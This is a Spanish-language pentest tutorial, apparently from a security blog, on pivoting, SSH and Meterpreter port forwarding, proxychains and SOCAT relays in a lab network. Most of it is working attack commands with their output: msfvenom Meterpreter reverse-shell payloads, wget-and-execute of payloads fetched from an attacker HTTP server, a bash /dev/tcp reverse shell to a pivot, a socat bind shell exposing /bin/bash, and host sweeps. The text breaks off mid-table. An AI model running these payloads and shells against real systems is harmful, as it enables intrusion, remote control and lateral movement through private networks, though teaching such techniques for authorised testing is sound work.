### Técnicas de Pivoting

**Pivoting** es una técnica de Red Team que consiste en usar un host comprometido como punto de salto hacia otros hosts ubicados en una red interna a la que no podemos acceder directamente desde nuestra máquina. El host comprometido actúa como intermediario o "puente de red", permitiéndonos alcanzar segmentos de red que de otra forma serían inaccesibles.

---

**Lateral Movement** es una técnica que consiste en moverse entre hosts o sistemas dentro de la misma red o segmento, sin necesariamente saltar entre redes distintas. Por ejemplo, comprometer un equipo y desde ahí acceder a otro equipo dentro de la misma red interna. A diferencia del pivoting, no implica cruzar hacia un segmento de red diferente, sino moverse horizontalmente dentro de la misma infraestructura.

---

**Tunneling** es una técnica que consiste en encapsular un protocolo dentro de otro con el objetivo de ocultar tráfico, evadir restricciones de firewall, o transportar comunicaciones a través de medios que normalmente no lo permitirían. Un ejemplo común es usar HTTP/HTTPS para disfrazar tráfico de C2, o DNS Tunneling para exfiltrar datos dentro de consultas DNS. El tunneling frecuentemente actúa como el mecanismo técnico que hace posible el pivoting.


----

### Identificación de NIC e IP en Pivoting

**¿Qué es una NIC?**

La **Network Interface Card (NIC)** es el componente que permite a un dispositivo comunicarse en una red. Cada NIC tiene:

- Una **dirección MAC** (identificador físico único)
- Una o más **direcciones IP** (identificador lógico de red)
- Puede ser **física** (ethernet, wifi) o **virtual** (loopback, túneles)

---

**¿Por qué es crítico en Pivoting?**

Cuando comprometemos una máquina, lo primero que debemos hacer es identificar sus interfaces de red porque:

- Una máquina con **múltiples NICs** puede estar conectada a **varias redes simultáneamente**
- Esa máquina se convierte en nuestro **punto de salto (pivot)** hacia redes internas a las que antes no podíamos llegar
- Revela la **topología de la red interna**

```
[Attacker] → [Compromised Machine] → [Hidden Internal Network]
              eth0: 192.168.1.50      eth1: 10.10.10.1
              (public network)        (internal network)
```

Comandos para identificar NICs e IPs

En Linux:

```
ifconfig
```

salida:

```
docker0: flags=4099<UP,BROADCAST,MULTICAST>  mtu 1500
        inet 172.17.0.1  netmask 255.255.0.0  broadcast 172.17.255.255
        ether `aa:bb:cc:dd:ee:ff`  txqueuelen 0  (Ethernet)
        RX packets 0  bytes 0 (0.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 0  bytes 0 (0.0 B)
        TX errors 0  dropped 6 overruns 0  carrier 0  collisions 0

eno1: flags=4099<UP,BROADCAST,MULTICAST>  mtu 1500
        ether `aa:bb:cc:dd:ee:ff`  txqueuelen 1000  (Ethernet)
        RX packets 0  bytes 0 (0.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 0  bytes 0 (0.0 B)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

lo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536
        inet 127.0.0.1  netmask 255.0.0.0
        inet6 ::1  prefixlen 128  scopeid 0x10<host>
        loop  txqueuelen 1000  (Local Loopback)
        RX packets 92  bytes 6960 (6.7 KiB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 92  bytes 6960 (6.7 KiB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

wlan0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 192.168.10.5  netmask 255.255.255.0  broadcast 192.168.10.255
        inet6 00:1A:2B:3C:4D:5E  prefixlen 64  scopeid 0x20<link>
        ether `aa:bb:cc:dd:ee:ff`  txqueuelen 1000  (Ethernet)
        RX packets 1183794  bytes 1712973080 (1.5 GiB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 647790  bytes 64849005 (61.8 MiB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

```

Podemos observar que el resultado anterior devolvió **4 NICs**, cada una con su identificador: `docker0`, `eno1`, `lo`, `wlan0`, seguido de información de configuración y estadísticas de tráfico. **Docker** es una NIC virtual creada por Docker para conectarse localmente a las imágenes de Docker. De forma similar, con las VPNs de **TryHackMe** o **HackTheBox** se crea una NIC virtual que nos permite conectarnos a esas máquinas.

En algunos sistemas Linux `ifconfig` no está instalado, así que si el comando `ifconfig` no funciona podemos usar:

```
ip -c a 
ip addr
ip addr show
```

---

En Windows

```
ipconfig
Get-NetIPAddress 
Get-NetAdapter
```

---
También debemos tener en cuenta las rutas de red de cada NIC, ya que no solo un router puede conectarnos a internet — cualquier dispositivo puede actuar como router. Podemos ver estas rutas con `ip route` o `netstat -r`. En Linux, con **AutoRoute** podemos agregar rutas automáticamente y dirigir el tráfico a través de un host pivot para alcanzar redes internas que antes eran inaccesibles desde nuestra máquina.

**Uso de netstat**

```
netstat -r 

Kernel IP routing table
Destination     Gateway         Genmask         Flags   MSS Window  irtt Iface
default         178.62.64.1     0.0.0.0         UG        0 0          0 eth0
10.10.10.0      10.10.14.1      255.255.254.0   UG        0 0          0 tun0
10.10.14.0      0.0.0.0         255.255.254.0   U         0 0          0 tun0
10.106.0.0      0.0.0.0         255.255.240.0   U         0 0          0 eth1
10.129.0.0      10.10.14.1      255.255.0.0     UG        0 0          0 tun0
178.62.64.0     0.0.0.0         255.255.192.0   U         0 0          0 eth0

```


Muchos sistemas operativos contienen su propia tabla de rutas, la cual les ayuda a tomar decisiones de enrutamiento. Por ejemplo, cuando se crea un paquete y necesita ser enviado, el sistema consulta la tabla de rutas para verificar hacia dónde debe enviar ese paquete antes de que salga de la máquina.


---


### Port Forwarding

**Port Forwarding** es una técnica que permite **redirigir tráfico de red** desde un puerto específico hacia otro host/puerto, permitiendo el acceso a servicios que de otra forma serían inaccesibles directamente.

**Principales tipos de Port Forwarding con SSH:**

```
# Local Port Forwarding
ssh -L [local_port]:[remote_host]:[remote_port] user@server

# Remote Port Forwarding
ssh -R [remote_port]:[local_host]:[local_port] user@server

# Dynamic Port Forwarding (SOCKS Proxy)
ssh -D [local_port] user@server
```

**Local** → Accedes a un servicio interno remoto.

**Remote** → El servidor accede a uno de tus servicios.

**Dynamic** → Crea un proxy SOCKS para enrutar múltiples conexiones.

---


**Local Port Forwarding**

Esto ocurre cuando **nosotros (atacante/cliente)** queremos acceder a un servicio que se ejecuta **internamente en la máquina objetivo**, el cual **no es directamente accesible** desde nuestra máquina.

```
[Your Machine] ----SSH----> [Target Machine] ----> [Internal Service]
  localhost:4444                                      127.0.0.1:8080
```

> La máquina objetivo tiene un servicio corriendo en su **localhost** (por ejemplo: base de datos, panel web) al cual **tú no puedes acceder directamente**, pero ella sí puede.

**Comenzamos escaneando la máquina objetivo**

```
 scapot -t 172.17.0.2 -m top -b


  ______           _______              __
 /      \         /       \            /  |
/$$$$$$  |  _______   ______  $$$$$$$  | ______   _$$ |_
$$ \__$$/  /       | /      \ $$ |__$$ |/      \ / $$   |
$$      \ /$$$$$$$/  $$$$$$  |$$    $$//$$$$$$  |$$$$$$/
 $$$$$$  |$$ |       /    $$ |$$$$$$$/ $$ |  $$ |  $$ | __
/  \__$$ |$$ \_____ /$$$$$$$ |$$ |     $$ \__$$ |  $$ |/  |
$$    $$/ $$       |$$    $$ |$$ |     $$    $$/   $$  $$/
 $$$$$$/   $$$$$$$/  $$$$$$$/ $$/       $$$$$$/     $$$$/


[+] Valid IP address -> 172.17.0.2
=== Scanning Top 90 ports ===

[*] Starting scan...
[*] Version detection activated (-b)
[00:00:00] [████████████████████████████████████████████▓] 89/90 ports (0s)
[+] Port 22     | SSH             | SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.14

═══════════════════════════════════════════════════
 Scan completed | 1 open port(s)
═══════════════════════════════════════════════════
  ► 22     │ SSH             │ SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.14
═══════════════════════════════════════════════════
 Detected OS  │ Linux/Unix
═══════════════════════════════════════════════════

```

> Esta herramienta es mía, creada en Rust

**Con Nmap**

```bash
 nmap -p- --open  -sV -Pn -n 172.17.0.2
Starting Nmap 7.98 ( https://nmap.org ) at 2026-03-02 20:10 -0500
Nmap scan report for 172.17.0.2
Host is up (0.000023s latency).
Not shown: 65534 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

```

|Parámetro|Qué hace|
|---|---|
|`nmap`|Ejecuta la herramienta de escaneo de puertos|
|`-p-`|Escanea **todos los puertos** (del 1 al 65535)|
|`--open`|Muestra **solo los puertos abiertos** (filtra los cerrados/filtrados)|
|`-sV`|Detecta la **versión del servicio** que corre en cada puerto|
|`-Pn`|**No hace ping** previamente, asume que el host está activo|
|`-n`|**No resuelve DNS**, va directo a la IP (más rápido)|
|`172.17.0.2`|La **IP objetivo** a escanear|

Entramos a la máquina objetivo y verificamos los **servicios corriendo internamente** y los **puertos en escucha** con `ss` o `netstat`

**ss**
```bash
 ss -tlnp
State        Recv-Q       Send-Q             Local Address:Port             Peer Address:Port      Process
LISTEN       0            511                    127.0.0.1:8080                  0.0.0.0:*
LISTEN       0            128                      0.0.0.0:22                    0.0.0.0:*
LISTEN       0            128                         [::]:22                       [::]:*

```

|Parámetro|Qué hace|
|---|---|
|`ss`|Herramienta para ver **conexiones y puertos de red**|
|`-t`|Muestra solo conexiones **TCP**|
|`-l`|Muestra solo puertos en estado **listen (LISTEN)**|
|`-n`|**No resuelve** nombres, muestra IPs y puertos numéricos|
|`-p`|Muestra el **proceso** asociado a cada puerto|

---

**Netstat** 
```bash
netstat -antp
(No info could be read for "-p": geteuid()=1001 but you should be root.)
Active Internet connections (servers and established)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 127.0.0.1:8080          0.0.0.0:*               LISTEN      -
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -
tcp        0     52 172.17.0.2:22           172.17.0.1:54942        ESTABLISHED -
tcp6       0      0 :::22
```

> No tenemos privilegios de **root**, por eso no muestra el **PID/Program name** de los procesos. Con `sudo` se mostraría completo.

| Parámetro | Qué hace                                                    |
| --------- | --------------------------------------------------------------- |
| `netstat` | Herramienta para ver **conexiones de red activas**                     |
| `-a`      | Muestra **todas** las conexiones (en escucha y establecidas)           |
| `-n`      | **No resuelve** nombres, muestra IPs y puertos numéricos         |
| `-t`      | Muestra solo conexiones **TCP**                                  |
| `-p`      | Muestra el **proceso/PID** asociado a cada conexión       |

Ahora que sabemos que la máquina tiene un servicio corriendo internamente, realizaremos `Port Forwarding` con SSH

```
ssh -L 1234:localhost:8080 kain@172.17.0.2
```

| Parámetro         | Qué hace                                              |
| ----------------- | --------------------------------------------------------- |
| `ssh`             | Ejecuta la conexión SSH                               |
| `-L`              | Indica **Local Port Forwarding**                       |
| `1234`            | Puerto en **tu máquina** donde escucharás          |
| `localhost:8080`  | Destino final visto **desde la máquina objetivo**     |
| `kain@172.17.0.2` | Usuario e IP de la **máquina objetivo**                 |

### Flujo visual:
```
[Your Machine]          [Target Machine]
localhost:80  --SSH-->  localhost:8080
     │                       │
     └── You access here     └── Internal web service
```

Verificamos en nuestra máquina que el túnel SSH se haya creado correctamente, comprobando que el puerto **1234** está en estado de escucha.

<img src="/budahacksecurity/uploads/md_images/pv/pv.png" style="max-width:100%; border-radius:8px;">

Una vez que el túnel SSH está creado correctamente, procedemos a escanear el puerto **1234** en nuestra máquina para identificar qué servidor o servicio corre en el puerto **8080** de la máquina objetivo.

```bash
nmap -p1234 -sV localhost


PORT     STATE SERVICE VERSION
1234/tcp open  http    Apache httpd 2.4.58 ((Ubuntu))

```

Accedemos desde el navegador a `http://localhost:1234` para visualizar el servicio web interno

<img src="/budahacksecurity/uploads/md_images/pv/pv2.png" style="max-width:100%; border-radius:8px;">

También podríamos reenviar múltiples puertos en el mismo comando SSH, simplemente agregando más flags `-L`.

```bash
ssh -L 1234:localhost:3306 -L 8080:localhost:80 kain@172.17.0.2
```


**Dynamic Port Forwarding**

En esta técnica se crea un **proxy SOCKS** en nuestra máquina, enrutando **todo el tráfico** a través de la máquina objetivo, permitiéndonos acceder a **múltiples servicios o máquinas** en la red interna sin necesidad de especificar un puerto fijo.

Verificamos las interfaces de red de la máquina a la que obtuvimos acceso y observamos que existe una interfaz **eth3** apuntando hacia otra red (**10.10.10.2**), la cual no es directamente accesible desde nuestra máquina atacante.

```
root@f8445a3b4d5e:/# ifconfig

eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 172.17.0.2  netmask 255.255.0.0  broadcast 172.17.255.255
        ether b2:3d:c3:99:1e:85  txqueuelen 0  (Ethernet)
        RX packets 202227  bytes 134390202 (134.3 MB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 164563  bytes 9450458 (9.4 MB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

eth3: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 10.10.10.3  netmask 255.255.254.0  broadcast 10.10.11.255
        ether da:07:21:9b:4e:61  txqueuelen 0  (Ethernet)
        RX packets 38  bytes 9236 (9.2 KB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 3  bytes 126 (126.0 B)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

lo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536
        inet 127.0.0.1  netmask 255.0.0.0
        inet6 ::1  prefixlen 128  scopeid 0x10<host>
        loop  txqueuelen 1000  (Local Loopback)
        RX packets 4  bytes 483 (483.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 4  bytes 483 (483.0 B)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions
```

Creamos un script bash y lo ejecutamos directamente en la máquina a la que tenemos acceso para enumerar hosts activos en la red **10.10.10.2**.

```bash
for i in $(seq 1 254); do (echo > /dev/tcp/10.10.10.$i/22) &>/dev/null && echo "[+] Active host: 10.10.10.$i"; done
```

<img src="/budahacksecurity/uploads/md_images/pv/pv3.png" style="max-width:100%; border-radius:8px;">

Encontramos otro host además del nuestro `10.10.10.3`, nos conectamos de nuevo por SSH:

```
ssh -D 9050 kain@172.17.0.2
```

Una vez conectados, necesitamos usar **proxychains** (o una herramienta similar) para enrutar los paquetes de cualquier herramienta a través del puerto 9050.

Lo instalamos con:

```bash
sudo pacman -S proxychains
```

Como podemos ver, el archivo de configuración ya viene preconfigurado para usar el puerto `9050`, que es el puerto por defecto de **TOR** con el protocolo socks4:

```bash
tail -3 /etc/proxychains.conf

# defaults set to "tor"
socks4  127.0.0.1 9050
```

<img src="/budahacksecurity/uploads/md_images/pv/pv4.png" style="max-width:100%; border-radius:8px;">

Como podemos observar en la siguiente imagen, logramos hacer **ping** a la máquina interna `10.10.10.2` desde nuestra máquina atacante `172.17.0.1`, usando la máquina comprometida `172.17.0.2` como **puente**, la cual tiene acceso a la red interna a través de su interfaz `10.10.10.3`.

```bash
 proxychains scapot -t 10.10.10.2 -m top -b
```

Observamos que con nuestra herramienta **scapot**, se encontraron **2 puertos abiertos** en la máquina interna:

```
═══════════════════════════════════════════════════
 Scan completed | 2 open port(s)
═══════════════════════════════════════════════════
  ► 22     │ SSH             │ SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.14
  ► 80     │ HTTP            │ Apache/2.4.58 (Ubuntu)
═══════════════════════════════════════════════════
 Detected OS  │ Linux/Unix
═══════════════════════════════════════════════════

```


**Usando Nmap**
Confirmamos los resultados usando **nmap** a través del túnel:

```bash
proxychains nmap -sV -sT -Pn 10.10.10.2 -v
```

```
Initiating NSE at 18:36
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  10.10.10.2:80  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  10.10.10.2:80  ...  OK
Completed NSE at 18:36, 0.05s elapsed
Nmap scan report for 10.10.10.2
Host is up, received user-set (0.00s latency).
Scanned at 2026-03-06 18:36:38 EST for 7s
Not shown: 998 closed tcp ports (conn-refused)
PORT   STATE SERVICE REASON  VERSION
22/tcp open  ssh     syn-ack OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    syn-ack Apache httpd 2.4.58 ((Ubuntu))
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```


Ambas herramientas confirman los mismos resultados: **SSH en el puerto 22** y **HTTP en el puerto 80**.

 **Accediendo al servicio web**

Al detectar el puerto 80, verificamos su contenido abriendo el navegador a través del proxy:

```bash
proxychains firefox 10.10.10.2
```

<img src="/budahacksecurity/uploads/md_images/pv/pv5.png" style="max-width:100%; border-radius:8px;">

Como se puede observar en la imagen, accedimos exitosamente al sitio web de la máquina interna, demostrando que el **túnel SOCKS** funciona correctamente.

Gracias al **dynamic port forwarding** de SSH, todo el tráfico que enrutemos a través de proxychains viajará por el túnel, permitiéndonos interactuar con la máquina interna `10.10.10.2` **como si estuviera en nuestra propia red**.

---


### Remote Port Forwarding

**Remote Port Forwarding** (`-R`) es una técnica de pivoting que permite redirigir conexiones desde un host remoto hacia nuestra máquina atacante. A diferencia de Dynamic Port Forwarding, aquí no somos nosotros quienes iniciamos conexiones hacia la red interna, sino que **forzamos a la víctima a conectarse a nosotros** a través del host pivot.

Esta técnica es especialmente útil en entornos reales donde existen **firewalls restrictivos** que bloquean conexiones entrantes hacia nuestra máquina, pero permiten que los hosts internos se conecten entre sí.


**1. Creamos el payload con msfvenom**

Generamos un payload de Meterpreter para Linux apuntando al **pivot** en el puerto `8080`, ya que la víctima no tiene acceso directo a nuestra máquina atacante:

```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp  LHOST=10.10.10.3 \ LPORT=8080  -f elf -o payload.elf
```

**2. Configuramos el listener en Metasploit**

En nuestra máquina atacante `172.17.0.1` configuramos el listener en el puerto `8000`:

```powershell
msfconsole -q
use exploit/multi/handler
set payload linux/x64/meterpreter/reverse_tcp
set LHOST 0.0.0.0
set LPORT 8000
run
```

**3. Transferimos el payload al pivot**

Copiamos el payload al pivot `172.17.0.2` vía `scp`:

```bash
scp payload.elf kain@172.17.0.2:~/
```

Luego iniciamos un servidor HTTP en el pivot para que la víctima pueda descargarlo:

```bash
python3 -m http.server 8123
```

Desde la víctima `10.10.10.2` descargamos y otorgamos permisos de ejecución al payload:

```bash
wget http://10.10.10.3:8123/payload.elf -O /tmp/payload.elf
chmod +x /tmp/payload.elf
```

**4. Creamos el túnel con Remote Port Forwarding**

Desde nuestra máquina atacante `172.17.0.1` establecemos el reenvío remoto. Le indicamos al pivot que escuche en el puerto `8080` y reenvíe todo el tráfico a nuestro listener en el puerto `8000`:

```bash
ssh -R 10.10.10.3:8080:0.0.0.0:8000 kain@172.17.0.2 -vN
```

**5. Ejecutamos el payload en la víctima**

Cuando el payload se ejecute en `10.10.10.2`, se conectará al pivot en el puerto `8080`, el cual redirigirá la conexión a nuestro listener en el puerto `8000`, estableciendo la sesión de Meterpreter:


<img src="/budahacksecurity/uploads/md_images/pv/pv6.png" style="max-width:100%; border-radius:8px;">


---

### Pivoting con Meterpreter

Hasta ahora hemos usado **SSH** como base para nuestras técnicas de pivoting. Sin embargo, en escenarios reales es común obtener acceso a un host mediante una sesión de **Meterpreter** en lugar de SSH. En estos casos, Metasploit ofrece sus propias herramientas de pivoting sin necesidad de depender de túneles SSH o proxychains.

Para este escenario partiremos desde cero, obteniendo una sesión de Meterpreter en el pivot `172.17.0.2` y desde ahí alcanzaremos la red interna `10.10.10.0/24`.


**1. Creamos el payload para el pivot**

```bash
msfvenom -p linux/x64/meterpreter_reverse_tcp LHOST=172.17.0.1 LPORT=4444 -f elf -o pivot.elf
```

**2. Configuramos el listener**

```bash
msfconsole -q
use exploit/multi/handler
set payload linux/x64/meterpreter/reverse_tcp
set LHOST 172.17.0.1
set LPORT 4444
run
```

**3. Transferimos y ejecutamos en el pivot `172.17.0.2`**

```bash
# From your attacker machine, start HTTP server
python3 -m http.server 8080

# From the pivot, download and execute
wget http://172.17.0.1:8080/pivot.elf -O /tmp/pivot.elf
chmod +x /tmp/pivot.elf
./pivot.elf
```

Una vez obtenida la sesión de Meterpreter en el pivot, verificamos las interfaces de red del sistema para confirmar que tiene acceso a la red interna:

````bash
meterpreter > ifconfig
```
```
Interface  1
============
Name         : lo
Hardware MAC : 00:00:00:00:00:00
MTU          : 65536
Flags        : UP,LOOPBACK
IPv4 Address : 127.0.0.1
IPv4 Netmask : 255.0.0.0
IPv6 Address : ::1
IPv6 Netmask : ffff:ffff:ffff:ffff:ffff:ffff::


Interface  2
============
Name         : eth0
Hardware MAC : ca:ec:97:f4:e9:50
MTU          : 1500
Flags        : UP,BROADCAST,MULTICAST
IPv4 Address : 172.17.0.2
IPv4 Netmask : 255.255.0.0


Interface  3
============
Name         : eth1
Hardware MAC : e2:3f:57:40:e1:83
MTU          : 1500
Flags        : UP,BROADCAST,MULTICAST
IPv4 Address : 10.10.10.3
IPv4 Netmask : 255.255.254.0
````

Confirmamos que el pivot tiene **dos interfaces de red**, `eth0` conectada a nuestra red atacante `172.17.0.0/16` y `eth1` conectada a la red interna `10.10.10.0/23`, convirtiéndolo en el puente ideal para alcanzar los hosts internos.

---

### Ping Sweep

Usamos el módulo `ping_sweep` para descubrir hosts activos en la red interna:

```bash
meterpreter > run post/multi/gather/ping_sweep RHOSTS=10.10.10.0/23
```

---

### Configuración del Proxy SOCKS de Metasploit

Para enrutar tráfico hacia la red interna `10.10.10.0/23` a través de la sesión de Meterpreter, configuramos el proxy SOCKS interno de Metasploit. Esta funcionalidad es equivalente a lo que veníamos haciendo con proxychains y SSH, pero integrada directamente en Metasploit, permitiéndonos comunicarnos con los hosts de la red interna sin herramientas externas.


Enviamos la sesión de Meterpreter a segundo plano y configuramos el proxy SOCKS interno de Metasploit:

```powershell
meterpreter > background
[*] Backgrounding session 1...

msf exploit(multi/handler) > use auxiliary/server/socks_proxy
msf auxiliary(server/socks_proxy) > set SRVPORT 9050
msf auxiliary(server/socks_proxy) > set SRVHOST 0.0.0.0
msf auxiliary(server/socks_proxy) > set version 4a
msf auxiliary(server/socks_proxy) > run

[*] Auxiliary module running as background job 0.
[*] Starting the SOCKS proxy server
```

|Parámetro|Valor|Descripción|
|---|---|---|
|`SRVPORT`|`9050`|Puerto en el que escuchará el proxy SOCKS|
|`SRVHOST`|`0.0.0.0`|Escucha en todas las interfaces|
|`version`|`4a`|Versión del protocolo SOCKS|

Con el proxy SOCKS corriendo en el puerto `9050`, Metasploit actúa como intermediario para enrutar tráfico hacia la red interna. Ahora necesitamos agregar una **ruta** para indicarle a Metasploit qué red alcanzar a través de la sesión de Meterpreter.

```bash
msf auxiliary(server/socks_proxy) > jobs

Jobs
====

  Id  Name                           Payload  Payload opts
  --  ----                           -------  ------------
  0   Auxiliary: server/socks_proxy

```

Una vez que verificamos que el proxy SOCKS está corriendo correctamente, procedemos a agregar la ruta hacia la red interna a través de la sesión de Meterpreter:

```bash
msf auxiliary(server/socks_proxy) > route add 10.10.10.0/23 1
[*] Route added
```

Verificamos que la ruta se creó correctamente:

```bash
msf auxiliary(server/socks_proxy) > route print

IPv4 Active Routing Table
=========================
   Subnet             Netmask            Gateway
   ------             -------            -------
   10.10.10.0         255.255.254.0      Session 1
```

Confirmamos que todo el tráfico dirigido a la red `10.10.10.0/23` será enrutado a través de la **sesión 1** de Meterpreter. Con esto, Metasploit puede alcanzar cualquier host de la red interna directamente, sin necesidad de proxychains ni túneles SSH.

Usamos el módulo auxiliar `scanner/portscan/tcp` para escanear el host `10.10.10.2` a través del túnel de Meterpreter:

```bash
msf auxiliary(server/socks_proxy) > use auxiliary/scanner/portscan/tcp
msf auxiliary(scanner/portscan/tcp) > set RHOSTS 10.10.10.2
msf auxiliary(scanner/portscan/tcp) > set PORTS 1-100
msf auxiliary(scanner/portscan/tcp) > run

[+] 10.10.10.2  - 10.10.10.2:22 - TCP OPEN
[+] 10.10.10.2  - 10.10.10.2:80 - TCP OPEN
[*] 10.10.10.2  - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

El escaneo detectó los puertos **22 (SSH)** y **80 (HTTP)** abiertos en la máquina interna `10.10.10.2`, confirmando que el pivoting a través de Meterpreter funciona correctamente. A diferencia de proxychains, no fue necesaria ninguna configuración externa, ya que Metasploit enruta el tráfico internamente a través de la sesión activa.

### Local Port Forwarding con Meterpreter

Volvemos a la sesión de Meterpreter para configurar el port forwarding. Esta técnica nos permite redirigir el tráfico del puerto `80` de la **víctima interna** `10.10.10.2` hacia nuestra máquina atacante en el puerto `8080`, haciéndolo accesible como si fuera un servicio local:


```bash
msf > sessions -i 1

meterpreter > portfwd add -l 8080 -p 80 -r 10.10.10.2
[*] Forward TCP relay created: 0.0.0.0:8080 -> 10.10.10.2:80

meterpreter > portfwd list

Active Port Forwards
====================
   Index  Local        Remote         Direction
   -----  -----        ------         ---------
   1      0.0.0.0:8080 10.10.10.2:80  Forward
```

Ahora podemos acceder al servicio web de la víctima directamente desde nuestro navegador:


```bash
firefox http://127.0.0.1:8080
```

<img src="/budahacksecurity/uploads/md_images/pv/pv7.png" style="max-width:100%; border-radius:8px;">


---

### Remote Port Forwarding con Meterpreter

El remote port forwarding en Meterpreter funciona a la inversa — **expone un puerto de tu máquina atacante hacia la víctima**. Útil para transferir archivos o recibir conexiones desde la red interna.

Ejecuta esto desde la sesión de Meterpreter:

```bash
meterpreter > portfwd add -R -l 4444 -L 172.17.0.1 -p 4444
```

|Flag|Descripción|
|---|---|
|`-R`|Activa el modo remoto|
|`-l`|Puerto que escuchará en la víctima|
|`-L`|IP de tu máquina atacante|
|`-p`|Puerto en tu máquina atacante hacia el que se redirige|

Con esto, cualquier conexión que llegue al puerto `1234` de la víctima será redirigida hacia el puerto `4444` de nuestra máquina atacante `172.17.0.1`.


---

### SOCAT 

**SOCAT** es una herramienta de terminal en Linux que permite crear canales de comunicación bidireccionales entre dos extremos de red. Actúa como un redirector que puede escuchar en un host y puerto, y reenviar esos datos hacia otra dirección IP y puerto. A diferencia de `netcat`, SOCAT es mucho más versátil y soporta:

|Característica|Descripción|
|---|---|
|**Protocolos**|TCP, UDP, SSL/TLS, sockets UNIX, IPv4, IPv6|
|**TTY interactivo**|Permite obtener una shell totalmente interactiva con `pty`|
|**SSL/TLS nativo**|Cifrado de tráfico sin herramientas externas como stunnel|
|**Conexiones múltiples**|Con `fork` acepta varias conexiones simultáneas|
|**Pivoting / Relay**|Reenvía tráfico entre distintas redes sin túneles SSH|
|**Ejecución de comandos**|Puede ejecutar binarios o shells con `EXEC:`|
|**Archivos y pipes**|Puede leer/escribir en archivos, FIFOs y dispositivos|
|**Port forwarding**|Redirige puertos locales hacia destinos remotos|

---

**Instalación**

Para instalar socat sin privilegios de root, podemos descargar un binario estático precompilado y ejecutarlo directamente sin instalación:

```bash
wget https://github.com/andrew-d/static-binaries/raw/master/binaries/linux/x86_64/socat
chmod +x socat
./socat
```

> Esto es especialmente útil en máquinas víctima durante un pentest donde no tenemos permisos de instalación.


---

**Configurando el Listener de SOCAT — Pivoting con Reverse Shell**

En este escenario usaremos la máquina objetivo como pivot para recibir una reverse shell desde la máquina interna, la cual no es directamente accesible desde nuestra máquina atacante.

**Flujo de conexión:**

INTERNAL MACHINE -> TARGET MACHINE (pivot) -> ATTACKER (listener)

**Paso 1 — Transferimos el binario a la máquina objetivo**

`Attacker Machine`:

```bash
python3 -m http.server
```

Inicia un servidor HTTP en el puerto 8000 para servir el binario.

`Target Machine`:

```bash
wget http://172.17.0.1:8000/socat -O /tmp/socat
chmod +x /tmp/socat
```

Descarga el binario y otorga permisos de ejecución.

<img src="/budahacksecurity/uploads/md_images/pv/pv8.png" style="max-width:100%; border-radius:8px;">

---

**Paso 2 — Iniciamos el listener**

`Attacker Machine`:

```bash
rustcat -lp 4444
```

Espera a recibir la reverse shell.

---

**Paso 3 — Iniciamos el relay en el pivot**

`Target Machine`:

```bash
./socat TCP4-LISTEN:8080,fork TCP4:172.17.0.1:4444
```

|Parámetro|Descripción|
|---|---|
|`TCP4-LISTEN:8080`|Escucha conexiones entrantes en el puerto 8080|
|`fork`|Crea un proceso hijo por cada conexión|
|`TCP4:172.17.0.1:4444`|Reenvía el tráfico hacia el atacante en el puerto 4444|

Redirige todo el tráfico que llega al puerto 8080 hacia el atacante en el puerto 4444.

---

**Paso 4 — Ejecutamos la reverse shell**

`Internal Machine`:

```bash
bash -i >& /dev/tcp/IP_PIVOT/8080 0>&1
```

|Parámetro|Descripción|
|---|---|
|`bash -i`|Ejecuta bash en modo interactivo|
|`>&`|Redirige stdout y stderr|
|`/dev/tcp/IP_PIVOT`|Conexión TCP hacia la IP del pivot|
|`/8080`|Puerto donde socat está escuchando en el pivot|
|`0>&1`|Redirige stdin hacia el mismo canal|

Lanza una shell inversa hacia el pivot, el cual la reenvía al atacante.

<img src="/budahacksecurity/uploads/md_images/pv/pv9.png" style="max-width:100%; border-radius:8px;">

>rustcat es una herramienta creada en Rust para recibir reverse shells y bind shells con PTY totalmente interactivo.

Podemos observar que tenemos una conexión con la máquina interna `10.10.10.3`.

---

**Configurando SOCAT Connect — Pivoting con Bind Shell**

En este escenario la máquina interna expone una shell en un puerto fijo, la máquina objetivo actúa como pivot reenviando el tráfico hacia ella, y el atacante se conecta para obtener acceso. A diferencia de la reverse shell donde la víctima inicia la conexión, en la bind shell es el atacante quien se conecta.

**Flujo de conexión:**

ATTACKER (connect) -> TARGET MACHINE (pivot) -> INTERNAL MACHINE (listener)


---

**Paso 1 — Exponemos la bind shell en la máquina interna**

La máquina interna queda escuchando en un puerto; cualquier conexión que llegue recibirá una bash. Como no es directamente accesible desde el atacante, el pivot se encargará de reenviar el tráfico.

`Internal Machine`:

```bash
socat TCP4-LISTEN:9999,fork EXEC:/bin/bash
```

| Parámetro          | Descripción                                        |
| ------------------ | -------------------------------------------------- |
